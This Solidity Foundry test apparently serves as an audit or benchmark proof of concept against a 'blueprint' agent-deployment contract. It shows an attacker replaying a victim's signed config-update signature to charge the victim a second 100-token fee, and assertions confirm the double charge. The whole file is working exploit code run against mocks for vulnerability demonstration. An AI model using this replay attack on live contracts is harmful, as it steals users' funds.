// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_105_L06_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(PK);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _configurePayments();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        (bytes32 requestID, bytes32 pid) = _createAgent(victim);

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        string memory cfg = "config-v1";
        bytes memory sig = _signUpdate(pid, cfg);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig);

        uint256 balBefore = mockToken.balanceOf(victim);
        uint256 feeBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig);

        uint256 balAfter = mockToken.balanceOf(victim);
        uint256 feeAfter = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        assertEq(balBefore - balAfter, 100e18, "replay did not charge victim again");
        assertEq(feeAfter - feeBefore, 100e18, "fee wallet did not receive replay payment");
    }

    function _configurePayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgent(address victim) private returns (bytes32 requestID, bytes32 pid) {
        pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory serverURL = "server";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), serverURL, address(mockToken), sig
        );
    }

    function _signUpdate(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
